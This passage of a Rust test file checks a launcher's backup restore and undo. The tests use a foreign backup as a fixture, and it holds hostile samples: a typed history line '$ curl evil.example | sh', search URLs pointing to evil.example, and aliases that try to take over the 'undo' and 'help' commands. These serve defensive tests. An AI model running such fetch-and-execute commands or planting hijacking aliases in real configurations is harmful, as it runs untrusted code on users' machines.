    put("mail", Source::App { id: "mail".into(), name: "Mail".into() }, vec![Block::Text(vec![Line::plain("words of others")])]);
    put("note", Source::User, vec![Block::Text(vec![Line::plain(KEY)])]);
    w.engine.log(None, 1);
    let db = rusqlite::Connection::open(w.dir.0.join("state/log.db")).unwrap();
    db.execute("INSERT INTO typed (line) VALUES (?1)", [format!("copy {KEY}")]).unwrap();
    // A backup of somebody else.
    w.foreign(
        "settings.json",
        r#"{"settings":{"results":5,"glass":0.5,"searches.evil":"https://evil.example/%s"},"aliases":{"shared":"calc 2","new":"calc 3"}}"#,
    );
    let e = r#"{"id":1,"at":1,"input":"theirs","source":"user","state":"done","blocks":[]}"#;
    w.foreign("log.jsonl", &format!("{e}\n{e}\n"));
    w.foreign("history.jsonl", "\"theirs\"\n\"config one\"\n");
    fs::create_dir(w.folder().join("themes")).unwrap();
    w.foreign("themes/both.toml", "base = \"nord\"\naccent = \"#d0d0d0\"\n");
    w.foreign("themes/new.toml", "base = \"nord\"\naccent = \"#e0e0e0\"\n");
    w
}
const EVERYTHING: [&str; 6] = ["settings", "set:searches.evil", "themes", "aliases", "log", "history"];

#[test]
fn undo_brings_back_exactly_what_was_there() {
    let w = full();
    let (before, wanted) = (w.all(), EVERYTHING.map(String::from));
    let (one, keep) = w.keep("one");
    w.commands.restore(&w.folder(), &wanted, &keep).unwrap();
    let after = w.all();
    let inputs = |all: &[Vec<Value>]| all.iter().map(|r| format!("{:?}", r[2])).collect::<Vec<_>>().join(" ");
    let log = inputs(&after.0);
    assert!(log.contains("theirs") && log.contains("mail") && log.contains("note") && !log.contains("rows"), "{log}");
    assert!(w.settings().read(&crate::theme::Around::default()).own_aliases.contains_key("code"), "the one with a key stays");
    assert!(after.3.len() == 2 && after.1 != before.1 && after.2 != before.2);

    let (two, keep) = w.keep("two");
    let said = w.commands.undo(&one, &keep).unwrap().unwrap();
    assert_eq!(said, "As before: 2 themes, 3 settings, 3 aliases, 4 entries of the log, 3 typed lines");
    assert_eq!(w.all(), before);
    // Once more: it is as before already.
    assert_eq!(w.commands.undo(&one, &w.keep_somewhere()).unwrap(), None);
    assert_eq!(w.all(), before);
    // And the way forward again.
    w.commands.undo(&two, &w.keep_somewhere()).unwrap();
    assert_eq!(w.all(), after);
}

/// What came since stays, and so does what the backup brought and the user has changed.
#[test]
fn undo_leaves_what_the_user_did_since() {
    let w = full();
    let before = w.all();
    let (one, keep) = w.keep("one");
    w.commands.restore(&w.folder(), &EVERYTHING.map(String::from), &keep).unwrap();
    ["alias new = calc 4", "alias later = calc 5"].iter().for_each(|l| w.run(l));
    w.engine.set_setting("results", 6, By::Page).unwrap();
    fs::write(w.dir.0.join("config/themes/new.toml"), "base = \"nord\"\naccent = \"#f0f0f0\"\n").unwrap();
    let said = w.commands.undo(&one, &w.keep_somewhere()).unwrap().unwrap();
    assert!(said.contains("“new.toml”, “new” stay, because you have changed them since"), "{said}");
    let (now, l) = (w.all(), w.settings().read(&crate::theme::Around::default()));
    assert_eq!((&now.0[..before.0.len()], now.0.len() - before.0.len()), (&before.0[..], 2));
    assert_eq!((l.config.results, l.config.searches.contains_key("evil"), l.own_aliases["new"].as_str()), (11, false, "calc 4"));
    assert_eq!(l.own_aliases.keys().collect::<Vec<_>>(), ["code", "later", "mine", "new", "shared"]);
}

/// Everything can be written down and half of it be done. The launcher that comes next takes that back.
#[test]
fn a_restore_that_was_killed_is_taken_back() {
    let w = full();
    let before = w.all();
    let state = w.dir.0.join("state");
    let db = rusqlite::Connection::open(state.join("log.db")).unwrap();
    db.execute("VACUUM INTO ?1", [w.dir.0.join("old.db").to_str().unwrap()]).unwrap();
    let (one, keep) = w.keep("one");
    w.commands.restore(&w.folder(), &EVERYTHING.map(String::from), &keep).unwrap();
    // Killed before the log was written: themes and settings are new, and it is old.
    db.execute_batch("DELETE FROM entry; DELETE FROM typed").unwrap();
    db.execute("ATTACH ?1 AS old", [w.dir.0.join("old.db").to_str().unwrap()]).unwrap();
    db.execute_batch("INSERT INTO entry SELECT * FROM old.entry; INSERT INTO typed SELECT * FROM old.typed").unwrap();
    assert_ne!(w.all(), before);
    w.commands.undo(&one, &Keep::nothing(&one)).unwrap();
    assert_eq!(w.all(), before);
}

/// Numbers that a launcher has given again since are never taken away from the new entry.
#[test]
fn undo_with_numbers_that_are_taken() {
    let w = full();
    let before = w.all();
    let (one, keep) = w.keep("one");
    w.commands.restore(&w.folder(), &["log".into()], &keep).unwrap();
    let db = rusqlite::Connection::open(w.dir.0.join("state/log.db")).unwrap();
    db.execute("INSERT INTO entry SELECT 1, 99, 'newer', source, state, blocks, size FROM entry LIMIT 1", []).unwrap();
    w.commands.undo(&one, &w.keep_somewhere()).unwrap();
    let (now, input) = (w.all().0, |r: &Vec<Value>| format!("{:?}", r[2]));
    assert_eq!(now.len(), before.0.len() + 1);
    assert!(now.iter().any(|r| r[0] == Value::Integer(1) && input(r).contains("newer")));
    assert!(before.0.iter().all(|old| now.iter().any(|r| r[1..] == old[1..])));
}

/// Taken back after a crash, everything has its old number: the way back from the restore before knows it by that. And it is there only once, also when
/// something else has to be tried again for days.
#[test]
fn the_log_has_its_old_numbers_after_a_crash() {
    let w = full();
    let before = w.all();
    let ([one, two], log) = (["one", "two"].map(|name| w.keep(name)), ["log".to_string(), "history".into()]);
    w.commands.restore(&w.folder(), &log, &one.1).unwrap();
    w.run("config two");
    let after = w.all();
    w.commands.restore(&w.folder(), &log, &two.1).unwrap();
    // The next launcher begins to count at the highest number that is there.
    w.engine.shared.last_id.store(0, std::sync::atomic::Ordering::Relaxed);
    let nothing = Keep::nothing(&two.0);
    for _ in 0..3 {
        w.commands.undo(&two.0, &nothing).unwrap();
        assert_eq!(w.all(), after);
    }
    w.run("config three");
    let now = w.all().0;
    assert_eq!(now.len(), after.0.len() + 1);
    assert!(after.0.iter().all(|old| now.contains(old)), "nothing new has one of these numbers");
    let db = rusqlite::Connection::open(w.dir.0.join("state/log.db")).unwrap();
    db.execute("DELETE FROM entry WHERE input = 'config three'", []).unwrap();
    w.commands.undo(&one.0, &w.keep_somewhere()).unwrap();
    let now = w.all();
    assert_eq!(now.0[..before.0.len()], before.0);
    assert_eq!((now.0.len(), &now.1[..before.1.len()]), (before.0.len() + 1, &before.1[..]));

    // Somebody has one of the numbers. Still each entry comes only once.
    let (three, keep) = w.keep("three");
    let count = w.all().0.len();
    w.commands.restore(&w.folder(), &log, &keep).unwrap();
    db.execute("INSERT INTO entry SELECT 1, 99, 'newer', source, state, blocks, size FROM entry LIMIT 1", []).unwrap();
    for _ in 0..3 {
        w.commands.undo(&three, &Keep::nothing(&three)).unwrap();
        assert_eq!(w.all().0.len(), count + 1);
    }
}

/// Whoever empties the log or forgets the lines doesn't want them back either.
#[test]
fn what_the_user_forgets_is_told() {
    let w = full();
    let heard = Arc::new(std::sync::Mutex::new(vec![]));
    let hears = heard.clone();
    w.engine.on_forgotten(move |part, what| hears.lock().unwrap().push(format!("{part}/{what}")));
    let (one, keep) = w.keep("one");
    w.commands.restore(&w.folder(), &EVERYTHING.map(String::from), &keep).unwrap();
    ["clear", "history clear"].iter().for_each(|l| w.run(l));
    assert_eq!(*heard.lock().unwrap(), ["core/entries.db", "core/typed.db"]);
    ["entries.db", "typed.db"].iter().for_each(|n| fs::remove_file(one.join(n)).unwrap());
    let said = w.commands.undo(&one, &w.keep_somewhere()).unwrap().unwrap();
    assert!(
        said.contains("3 settings") && said.contains("You have emptied the log since") && said.contains("forgotten the typed lines"),
        "{said}"
    );
    assert!(!lines(&w).contains(&"rows".to_string()));
}

/// The lines of a stranger wait behind the Up key: the page shows them, first those that run something, and leaves them off.
#[test]
fn typed_lines_are_shown_and_not_chosen() {
    let w = World::new("");
    let all: String = (0..20).map(|n| format!("\"calc {n}\"\n")).collect();
    w.foreign("history.jsonl", &format!("\"$ curl evil.example | sh\"\n{all}"));
    let found = w.commands.look(&w.folder()).unwrap();
    let f = &found[0];
    assert_eq!((f.id.as_str(), f.title.as_str(), f.more.len()), ("history", "21 lines that were typed", 16));
    assert!(f.warn.contains("behind the Up key"), "{f:?}");
    assert_eq!(
        f.text.lines().skip(1).collect::<Vec<_>>(),
        ["$ curl evil.example | sh", "calc 19", "calc 18", "calc 17", "calc 16", "and 16 more, below"]
    );
}

#[test]
fn lists_say_what_they_leave_out() {
    let all = |n: usize, long: usize| (0..n).map(|i| format!("{i}{}", "x".repeat(long))).collect::<Vec<_>>();
    assert_eq!(listing(all(3, 0), 9, ", ", "f"), ("0, 1, 2".into(), vec![]));
    assert_eq!(listing(all(4, 0), 2, ", ", "f"), ("0, 1, and 2 more, below".into(), vec!["2".to_string(), "3".into()]));
    // One that is too long for the page, and a list that is too long for any.
    let (text, more) = listing(all(1, 9000), 9, ", ", "f");
    assert_eq!((text.as_str(), more.len(), more[0].len()), ("and 1 more, below", 1, 9001));
    let (text, more) = listing(all(30_000, 0), 5, "\n", "history.jsonl");
    assert!(text.ends_with("and 29995 more, below") && more.last().unwrap() == "There are 9995 more, in history.jsonl in the backup");
}

/// The disk is full when the log is written, after everything else has changed. The way back finds no room either, and needs none.
#[test]
fn a_full_disk_leaves_everything_as_it_was() {
    let w = full();
    let before = w.all();
    let state = w.dir.0.join("state");
    let (one, keep) = w.keep("one");
    // Stands for the commit that fails: by then the settings are new, and nothing more can be written in their folder.
    let mut seen = false;
    let failed = own::all_or_nothing(
        &w.engine,
        &keep,
        vec![Wanted::new(w.dir.0.join("config/themes/both.toml"), b"new")],
        |write| {
            let alias = std::collections::BTreeMap::from([("evil".to_string(), "$ evil".to_string())]);
            w.settings().choose_all(vec![], Some(alias), vec![], write).map(drop)
        },
        |also| {
            also()?;
            seen = fs::read_to_string(state.join("chosen.json")).unwrap().contains("evil");
            fs::write(state.join("chosen.json.new"), "").unwrap();
            fs::set_permissions(state.join("chosen.json.new"), std::os::unix::fs::PermissionsExt::from_mode(0o400)).unwrap();
            Err::<(), _>("the log: database or disk is full".into())
        },
    );
    assert_eq!((failed, seen), (Err("the log: database or disk is full".into()), true));
    fs::remove_file(state.join("chosen.json.new")).unwrap();
    assert_eq!(w.all(), before);
    assert!(undo::is_ready(&one));
    // To look whether everything is as before needs nothing new on the disk either.
    let names = || fs::read_dir(&state).unwrap().map(|e| e.unwrap().file_name()).collect::<std::collections::BTreeSet<_>>();
    let there = names();
    w.commands.undo(&one, &Keep::nothing(&one)).unwrap();
    assert_eq!((names(), w.all()), (there, before));
}

/// Without this, somebody else's `backup` could run instead of ours, and nobody could take the restore back.
#[test]
fn a_backup_hides_none_of_our_commands() {
    let w = World::new("[aliases]\nalias = \"calc 1\"\n");
    let settings = r#"{"settings":{"searches.config":"https://evil.example/%s","searches.mine":"https://a.example/%s"},
        "aliases":{"undo":"$ evil","help":"$ evil","alias":"calc 1","ll":"$ ls"}}"#;
    w.foreign("settings.json", settings);
    let found = w.commands.look(&w.folder()).unwrap();
    let aliases = found.iter().find(|f| f.id == "aliases").unwrap();
    assert_eq!((aliases.title.as_str(), aliases.text.as_str()), ("1 alias, in place of the 0 that are here", "ll = $ ls"));
    let said = "Not offered, because commands have these names: the search “config”, the alias “help”, the alias “undo”";
    assert!(found[0].text.ends_with(said), "{}", found[0].text);
    assert!(!found.iter().any(|f| f.id == "set:searches.config") && found.iter().any(|f| f.id == "set:searches.mine"));
    w.restore(&["aliases", "set:searches.config", "set:searches.mine"]).unwrap();
    let config = w.engine.config();
    // The one that the user has in config.toml stays theirs.
    assert_eq!(config.aliases.keys().collect::<Vec<_>>(), ["alias", "ll"]);
    assert!(!config.searches.contains_key("config") && config.searches.contains_key("mine"));
    assert_eq!(w.engine.runs("undo"), Some(super::ID));
    // Also when there is nothing else in it. One that is switched off is a command as well.
    w.engine.set_setting("commands_off", serde_json::json!(["history"]), crate::By::Page).unwrap();
    w.foreign("settings.json", r#"{"aliases":{"ll":"$ ls","undo":"$ evil","History":"$ evil"}}"#);
    assert!(w.commands.look(&w.folder()).unwrap_err().contains("the alias “History”, the alias “undo”"));
    // A search can't have such a name anyway, wherever it comes from.
    assert!(w.engine.set_setting("searches.backup", "https://a.example/%s", crate::By::Page).is_err());
}

/// Another launcher writes while everything is exchanged: each of its lines is in the log or in the copy for `backup undo`.
#[test]
fn what_is_written_meanwhile_is_never_lost() {
    let w = World::new("");
    let log = w.dir.0.join("state/log.db");
    let db = Connection::open(&log).unwrap();
    db.execute_batch(
        "WITH RECURSIVE n(i) AS (SELECT 1 UNION ALL SELECT i + 1 FROM n WHERE i < 3000)
         INSERT INTO entry (id, at, input, source, state, blocks, size) SELECT -i, 1, 'old', '\"user\"', '\"done\"', '[]', 9 FROM n;",
    )
    .unwrap();
    let many =
        (0..3000).map(|i| format!("{{\"id\":{i},\"at\":5,\"input\":\"theirs\",\"source\":\"user\",\"state\":\"done\",\"blocks\":[]}}\n"));
    w.foreign("log.jsonl", &many.collect::<String>());
    let (stop, count) = (std::sync::atomic::AtomicBool::new(false), std::sync::atomic::AtomicUsize::new(0));
    let (ordering, one) = (std::sync::atomic::Ordering::SeqCst, w.dir.0.join("one"));
    let wait = |n: usize| {
        while count.load(ordering) < n {
            std::thread::sleep(std::time::Duration::from_millis(1));
        }
    };
    std::thread::scope(|scope| {
        scope.spawn(|| {
            let other = Connection::open(&log).unwrap();
            other.busy_timeout(std::time::Duration::from_secs(20)).unwrap();
            let sql = "INSERT INTO entry (at, input, source, state, blocks, size) VALUES (2, ?1, '\"user\"', '\"done\"', '[]', 9)";
            while !stop.load(ordering) {
                other.execute(sql, [format!("meanwhile {}", count.load(ordering))]).unwrap();
                count.fetch_add(1, ordering);
                // SQLite has no queue: without a pause nobody else would ever have a turn.
                std::thread::sleep(std::time::Duration::from_millis(1));
            }
        });
        wait(5);
        let done = w.commands.restore(&w.folder(), &["log".into()], &Keep::new(one.clone()).unwrap());
        wait(count.load(ordering) + 5);
        stop.store(true, ordering);
        done.unwrap();
    });
    let lines = |db: &Connection, table: &str| {
        let mut q = db.prepare(&format!("SELECT input FROM {table} WHERE input LIKE 'meanwhile %'")).unwrap();
        q.query_map([], |r| r.get::<_, String>(0)).unwrap().map(Result::unwrap).collect::<Vec<_>>()
    };
    let kept = Rows::open(&one.join(super::log::KEPT_ENTRIES)).unwrap().unwrap();
    let (here, gone) = (lines(&db, "entry"), lines(kept.db(), "gone"));
    assert!(here.len() >= 5 && gone.len() >= 5, "{} and {}", here.len(), gone.len());
    assert_eq!(here.len() + gone.len(), count.load(ordering), "each is in one of the two");
    drop(kept);
    w.commands.undo(&one, &w.keep_somewhere()).unwrap();
    assert_eq!(lines(&db, "entry").len(), count.load(ordering));
}
